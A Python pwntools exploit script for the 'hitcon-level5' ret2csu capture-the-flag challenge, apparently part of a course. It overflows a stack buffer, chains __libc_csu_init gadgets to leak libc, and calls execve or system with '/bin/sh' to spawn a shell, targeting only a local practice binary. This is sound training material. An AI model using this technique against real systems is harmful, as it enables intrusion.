#!/usr/bin/env python3
"""阶段 6（中级扩展 ret2csu）：用 __libc_csu_init gadget 组织多次调用。

题目来源：
    https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2__libc_csu_init/hitcon-level5
    SHA-256: 16c4c3a872b2cf50dfead622fee7f2087fe5472882a8179dc67eda7b7c2e7ab6

题目条件：
    - 64 位 x86-64，NX 开启、No PIE、Partial RELRO、无 canary。
    - vulnerable_function 中 char buf[128]，read(0, buf, 512) 可溢出。
    - 二进制中没有 system、"/bin/sh"；需要先泄漏 libc，再写入参数。

`__libc_csu_init` 的两个 gadget：
    0x40061a: pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
    0x400600: mov rdx, r13 ; mov rsi, r14 ; mov edi, r15d ;
              call qword ptr [r12 + rbx*8] ; ...
    因此 r12 是“函数指针所在地址”，r13=rdx，r14=rsi，r15d=edi；
    rbx=0、rbp=1 时 call 只执行一次。

三阶段（每阶段结束回到 main）：
    1. write(1, write_got, 8)     泄漏 libc 中 write 的地址；
    2. read(0, bss, 16)           写入 execve 地址和 "/bin/sh"；
    3. execve(bss+8, 0, 0)        通过 call [bss] 执行；
       也可用 --method system 改为 system(bss+8)（system 只需 rdi；
       execve 还需要 rsi=argv=0、rdx=envp=0）。

实际 libc 同样从 /proc/<pid>/maps 读取；题目附带的是 glibc 2.23，本机实际
加载的是 glibc 2.35，偏移不同。脚本用 process.libs() 的 base 精确校验；
指定 --libc 时还会比对文件 SHA-256。

本脚本只启动本地题目进程，不连接任何外部服务。
"""

from __future__ import annotations

import argparse
import hashlib
import sys
import time
from pathlib import Path

from pwn import ELF, context, p64, process, u64

CASE_DIR = Path(__file__).resolve().parent
DEFAULT_TARGET = CASE_DIR / "target" / "level5"

RET_OFFSET = 0x88  # buf[128] + saved rbp(8)
CSU_END = 0x40061A  # pop rbx/rbp/r12/r13/r14/r15; ret
CSU_FRONT = 0x400600  # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]
CSU_PAD = 0x38  # call 返回后：add rsp,8 + 6 个 pop 占位
RET_GADGET = 0x400624  # 纯 ret，用于把 csu_front 入口的栈对齐再移动 8 字节


def csu(rbx, rbp, r12, r13, r14, r15, last, align=False) -> bytes:
    """构造一次 csu 调用；last 是调用结束后的返回地址。

    align=True 时在 csu_end 与 csu_front 之间插入一个纯 ret，使
    csu_front 中 call 的目标函数入口满足 x86-64 的 16 字节栈对齐。
    system 会使用 movaps 等指令，对齐不正确会 SIGSEGV；execve 系统
    调用不依赖这个对齐。
    """
    payload = b"A" * RET_OFFSET
    payload += p64(CSU_END)
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    if align:
        payload += p64(RET_GADGET)
    payload += p64(CSU_FRONT)
    payload += b"B" * CSU_PAD
    payload += p64(last)
    return payload


def find_loaded_libc(
    io, override: Path | None
) -> tuple[Path, Path | None, int | None]:
    """返回 (用于解析偏移的 libc, 进程实际加载的 libc, 实际 base)。

    指定 override 时，仍返回进程实际路径，供 SHA-256 和 base 校验。
    """
    actual_path = None
    actual_base = None
    libs = None
    try:
        libs = io.libs()
    except Exception as exc:
        if override is None:
            raise RuntimeError(f"无法读取进程映射来定位 libc：{exc}") from exc

    if libs:
        candidates = [
            (Path(path).resolve(), base)
            for path, base in libs.items()
            if path.endswith("libc.so.6")
        ]
        if candidates:
            actual_path, actual_base = candidates[0]

    if override is not None:
        return override.resolve(), actual_path, actual_base
    if actual_path is None:
        raise RuntimeError("进程映射中没有找到 libc.so.6，请用 --libc 指定")
    return actual_path, actual_path, actual_base


def file_sha256(path: Path) -> str:
    digest = hashlib.sha256()
    with path.open("rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            digest.update(chunk)
    return digest.hexdigest()


def wait_for(io, needle: bytes, timeout: float, what: str) -> bool:
    try:
        data = io.recvuntil(needle, timeout=timeout)
    except EOFError:
        print(f"[!] 进程在等待{what}时意外结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 等待{what}时出错：{exc}", file=sys.stderr)
        return False
    if needle not in data:
        print(f"[!] 等待{what}超时（{timeout}s）", file=sys.stderr)
        return False
    return True


def run_check(io, timeout: float, delay: float) -> bool:
    marker = b"STAGE6_RET2CSU_OK_42"
    time.sleep(delay)
    try:
        io.sendline(b"echo STAGE6_RET2CSU_OK_$((40 + 2))")
    except (EOFError, OSError) as exc:
        print(f"[!] 发送验证命令失败（进程可能已退出）：{exc}", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 发送验证命令时出错：{exc}", file=sys.stderr)
        return False
    try:
        out = io.recvuntil(marker, timeout=timeout)
    except EOFError:
        print("[!] shell 在返回标记前结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 读取 shell 输出时出错：{exc}", file=sys.stderr)
        return False
    if marker not in out:
        print(f"[!] 未在 {timeout}s 内看到 {marker.decode()}", file=sys.stderr)
        return False
    try:
        io.sendline(b"exit")
    except Exception:
        pass
    return True


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2csu 本地复现（阶段 6）")
    parser.add_argument(
        "--target",
        type=Path,
        default=DEFAULT_TARGET,
        help=f"题目二进制路径（默认：{DEFAULT_TARGET}）",
    )
    parser.add_argument(
        "--libc",
        type=Path,
        default=None,
        help="指定 libc；脚本会比对它与进程实际加载 libc 的 SHA-256 和 base",
    )
    parser.add_argument("--check", action="store_true", help="非交互验证")
    parser.add_argument(
        "--method",
        choices=["execve", "system"],
        default="execve",
        help="最终调用的 libc 函数（默认 execve，课件方案）",
    )
    parser.add_argument("--timeout", type=float, default=5.0, help="接收超时秒数")
    parser.add_argument(
        "--delay",
        type=float,
        default=0.5,
        help="阶段之间发送下一批数据前的等待秒数（默认 0.5）",
    )
    args = parser.parse_args()

    target = args.target.resolve()
    if not target.is_file():
        print(f"[!] 未找到题目文件：{target}", file=sys.stderr)
        print("[!] 请按 analysis.md 获取并校验题目。", file=sys.stderr)
        return 2

    try:
        context.binary = ELF(str(target), checksec=False)
    except Exception as exc:
        print(f"[!] 无法解析题目 ELF：{exc}", file=sys.stderr)
        return 2
    context.log_level = "info"
    if context.binary.arch != "amd64":
        print(f"[!] 预期 amd64，实际为 {context.binary.arch}", file=sys.stderr)
        return 2

    try:
        write_got = context.binary.got["write"]
        read_got = context.binary.got["read"]
        bss = context.binary.bss()
        main_addr = context.binary.symbols["main"]
    except Exception as exc:
        print(
            f"[!] 目标 ELF 缺少所需的符号/GOT/bss（{exc}）；请确认题目文件",
            file=sys.stderr,
        )
        return 2
    print(
        f"[*] write@got={write_got:#x}, read@got={read_got:#x}, "
        f"bss={bss:#x}, main={main_addr:#x}"
    )

    try:
        io = process([str(target)])
    except Exception as exc:
        print(f"[!] 启动本地题目进程失败：{exc}", file=sys.stderr)
        return 1

    try:
        if not wait_for(io, b"Hello, World\n", args.timeout, "第一次 Hello"):
            return 1

        try:
            libc_path, actual_libc_path, actual_libc_base = find_loaded_libc(
                io, args.libc
            )
            libc = ELF(str(libc_path), checksec=False)
        except Exception as exc:
            print(f"[!] 定位/解析 libc 失败：{exc}", file=sys.stderr)
            return 1

        if libc.arch != "amd64":
            print(f"[!] libc 架构不是 amd64：{libc.arch}", file=sys.stderr)
            return 1

        try:
            off_write = libc.symbols["write"]
            off_target = libc.symbols[args.method]
        except Exception as exc:
            print(f"[!] libc 中缺少 write/{args.method}：{exc}", file=sys.stderr)
            return 1

        if args.libc is not None:
            print(f"[*] 指定 libc：{libc_path}")
            if actual_libc_path is not None:
                print(f"[*] 进程实际加载：{actual_libc_path}")
                try:
                    spec_hash = file_sha256(libc_path)
                    actual_hash = file_sha256(actual_libc_path)
                except Exception as exc:
                    print(f"[!] 计算 libc SHA-256 失败：{exc}", file=sys.stderr)
                    return 1
                if spec_hash != actual_hash:
                    print(
                        "[!] 指定 libc 与进程实际加载的 libc 不同：",
                        file=sys.stderr,
                    )
                    print(f"    {libc_path}  {spec_hash}", file=sys.stderr)
                    print(f"    {actual_libc_path}  {actual_hash}", file=sys.stderr)
                    return 1
                print("[*] 指定 libc 与进程实际加载的 libc SHA-256 一致")
            else:
                print(
                    "[!] 未能读取进程映射；无法校验指定 libc 的 SHA-256/base",
                    file=sys.stderr,
                )
        else:
            print(f"[*] 实际 libc：{libc_path}")
        if actual_libc_base is not None:
            print(f"[*] 进程映射中的 libc base：{actual_libc_base:#x}")
        print(f"[*] 最终调用：{args.method}")
        print(f"[*] 偏移：write={off_write:#x}, {args.method}={off_target:#x}")

        # --- phase 1: write(1, write_got, 8) ---
        io.send(csu(0, 1, write_got, 8, write_got, 1, main_addr))
        try:
            leak_bytes = io.recvn(8, timeout=args.timeout)
        except EOFError:
            print("[!] 读取 write 泄漏时进程结束（EOF）", file=sys.stderr)
            return 1
        except Exception as exc:
            print(f"[!] 读取 write 泄漏时出错：{exc}", file=sys.stderr)
            return 1
        if len(leak_bytes) != 8:
            print(f"[!] write 泄漏不完整：{leak_bytes!r}", file=sys.stderr)
            return 1

        leaked_write = u64(leak_bytes)
        libc_base = leaked_write - off_write
        print(f"[*] 泄漏 write = {leaked_write:#x}")

        if actual_libc_base is not None:
            if libc_base != actual_libc_base:
                print(
                    f"[!] 计算的 libc base {libc_base:#x} 与进程实际 "
                    f"{actual_libc_base:#x} 不一致；--libc 与运行进程的 libc 不同",
                    file=sys.stderr,
                )
                return 1
        elif libc_base & 0xFFF:
            print(
                "[!] libc base 不是页对齐，--libc 可能与实际加载的 libc 不一致",
                file=sys.stderr,
            )
            return 1

        target_addr = libc_base + off_target
        print(f"[*] libc base = {libc_base:#x}, {args.method} = {target_addr:#x}")

        if not wait_for(io, b"Hello, World\n", args.timeout, "第二次 Hello"):
            return 1

        # --- phase 2: read(0, bss, 16) ---
        io.send(csu(0, 1, read_got, 16, bss, 0, main_addr))
        time.sleep(args.delay)  # 等第一次 read(512) 返回、csu 的 read 开始
        io.send(p64(target_addr) + b"/bin/sh\x00")

        if not wait_for(io, b"Hello, World\n", args.timeout, "第三次 Hello"):
            return 1

        # --- phase 3: 调用 bss 中保存的函数指针，rdi=bss+8 ---
        # execve 需要 rsi=argv=0、rdx=envp=0；system 只使用 rdi。
        # system 需要额外一个 ret 修正栈对齐，execve 不需要。
        io.send(
            csu(0, 1, bss, 0, 0, bss + 8, main_addr,
                align=(args.method == "system"))
        )

        if args.check:
            if run_check(io, args.timeout, args.delay):
                print(
                    f"[+] 验证通过：{args.method}('/bin/sh') 执行了 "
                    "echo STAGE6_RET2CSU_OK_42"
                )
                return 0
            print(f"[!] 验证失败：未确认 {args.method}('/bin/sh') 成功", file=sys.stderr)
            return 1

        io.interactive()
        return 0
    finally:
        io.close()


if __name__ == "__main__":
    raise SystemExit(main())
